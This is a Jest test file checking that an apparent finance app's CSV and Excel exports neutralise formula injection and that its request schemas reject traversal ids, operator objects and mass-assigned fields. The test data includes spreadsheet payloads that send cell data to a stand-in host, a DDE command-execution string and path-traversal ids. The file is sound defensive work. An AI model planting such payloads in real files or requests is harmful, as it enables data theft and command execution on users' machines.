/** @jest-environment node */
import { toCsv } from "../../utils/csv";
import { buildXlsx } from "../../utils/xlsx";
import {
  CategoryInputSchema,
  RecurrentTransactionInputSchema,
  TransactionInputSchema,
  TransactionUpdateSchema,
  UserUpdateSchema,
} from "../../schemas";

/** What a spreadsheet would run if a cell started with it. */
const FORMULAS = [
  "=1+1",
  '=HYPERLINK("https://evil.example?"&A1,"click")',
  "=cmd|' /C calc'!A0",
  "+1+1",
  "-1+1",
  "@SUM(1+1)",
  "\t=1+1",
  "\r=1+1",
  '=IMPORTXML(CONCAT("https://evil.example/?",A1),"//a")',
];

describe("export: text that looks like a formula", () => {
  it.each(FORMULAS)("CSV writes %p as text", (payload) => {
    const [, row] = toCsv([["name"], [payload]])
      .replace(/^﻿/, "")
      .split("\r\n");
    const cell = row.startsWith('"') ? row.slice(1, -1).replace(/""/g, '"') : row;
    expect(cell).toBe(`'${payload}`);
  });

  it("CSV keeps a hostile value inside its own cell", () => {
    const csv = toCsv([
      ["name", "amount"],
      ['x",=1+1,"y\r\n=2+2', 5],
    ]);
    // One header row, one data row: the quotes and the line break didn't open a new cell or row.
    expect(csv.match(/\r\n(?=(?:[^"]*"[^"]*")*[^"]*$)/g)).toHaveLength(2);
    expect(csv).toContain('"x"",=1+1,""y\r\n=2+2",5');
  });

  it("Excel stores every text cell as an inline string, never as a formula", () => {
    const xlsx = Buffer.from(
      buildXlsx([{ name: "Activity", rows: [["name"], ...FORMULAS.map((f) => [f])] }])
    );
    const text = xlsx.toString("latin1");
    expect(text).not.toMatch(/<f[ >]/);
    expect(text).not.toContain("<script");
  });

  it("Excel escapes markup in names", () => {
    const xlsx = Buffer.from(
      buildXlsx([{ name: "Activity", rows: [["name"], ['</t></is></c><c><f>1+1</f></c>&"']] }])
    ).toString("latin1");
    expect(xlsx).not.toContain("<f>1+1</f>");
  });
});

const HOSTILE_IDS = [
  "a/b",
  "../users/victim",
  "users/victim/x",
  "",
  " ",
  "a".repeat(129),
  "a\u0000b",
];

describe("ids in a request body", () => {
  const transaction = {
    domain: "EXPENSE",
    categoryId: "cat1",
    name: "Rent",
    amount: 10,
    currency: "USD",
    occurredAt: "2026-12-01T00:00:00.000Z",
  };
  const item = { ...transaction, frequency: "MONTHLY", startDate: "2026-12-01T00:00:00.000Z" };

  it("accepts ordinary ids", () => {
    expect(TransactionInputSchema.safeParse(transaction).success).toBe(true);
    expect(RecurrentTransactionInputSchema.safeParse(item).success).toBe(true);
  });

  it.each(HOSTILE_IDS.filter(Boolean))("refuses %p wherever a document is referenced", (id) => {
    expect(TransactionInputSchema.safeParse({ ...transaction, categoryId: id }).success).toBe(
      false
    );
    expect(TransactionInputSchema.safeParse({ ...transaction, accountId: id }).success).toBe(false);
    expect(TransactionInputSchema.safeParse({ ...transaction, tags: [id] }).success).toBe(false);
    expect(TransactionUpdateSchema.safeParse({ paymentMethodId: id }).success).toBe(false);
    expect(RecurrentTransactionInputSchema.safeParse({ ...item, categoryId: id }).success).toBe(
      false
    );
    expect(
      CategoryInputSchema.safeParse({ domain: "EXPENSE", name: "Food", parentId: id }).success
    ).toBe(false);
  });

  it("refuses an object or an array where an id belongs", () => {
    for (const id of [{ $ne: "" }, ["cat1"], 7, null, true]) {
      expect(TransactionInputSchema.safeParse({ ...transaction, categoryId: id }).success).toBe(
        false
      );
    }
  });
});

describe("fields a request must not be able to set", () => {
  it("drops an owner, a creation date or anything unknown from a transaction", () => {
    const parsed = TransactionInputSchema.safeParse({
      domain: "EXPENSE",
      categoryId: "cat1",
      name: "Rent",
      amount: 10,
      currency: "USD",
      occurredAt: "2026-12-01T00:00:00.000Z",
      userId: "auth0|victim",
      createdAt: "1999-01-01",
      recurrentTransactionId: "theirs",
      __proto__: { admin: true },
    });
    if (parsed.success) {
      expect(parsed.data).not.toHaveProperty("userId");
      expect(parsed.data).not.toHaveProperty("createdAt");
      expect(parsed.data).not.toHaveProperty("recurrentTransactionId");
      expect(({} as { admin?: boolean }).admin).toBeUndefined();
    } else {
      // A strict schema refusing the whole body is just as good.
      expect(parsed.success).toBe(false);
    }
  });

  it("doesn't let a profile update touch drafts, activity stamps or creation date", () => {
    const parsed = UserUpdateSchema.safeParse({
      mainCurrency: "EUR",
      expenseDrafts: [],
      lastSeenAt: "x",
      createdAt: "x",
      isAdmin: true,
    });
    if (parsed.success) {
      for (const key of ["expenseDrafts", "lastSeenAt", "createdAt", "isAdmin"]) {
        expect(parsed.data).not.toHaveProperty(key);
      }
    } else {
      expect(parsed.success).toBe(false);
    }
  });

  it("caps the length of free text", () => {
    const long = "x".repeat(5000);
    expect(
      TransactionInputSchema.safeParse({
        domain: "EXPENSE",
        categoryId: "cat1",
        name: long,
        amount: 10,
        currency: "USD",
        occurredAt: "2026-12-01T00:00:00.000Z",
      }).success
    ).toBe(false);
    expect(TransactionUpdateSchema.safeParse({ note: long }).success).toBe(false);
  });
});
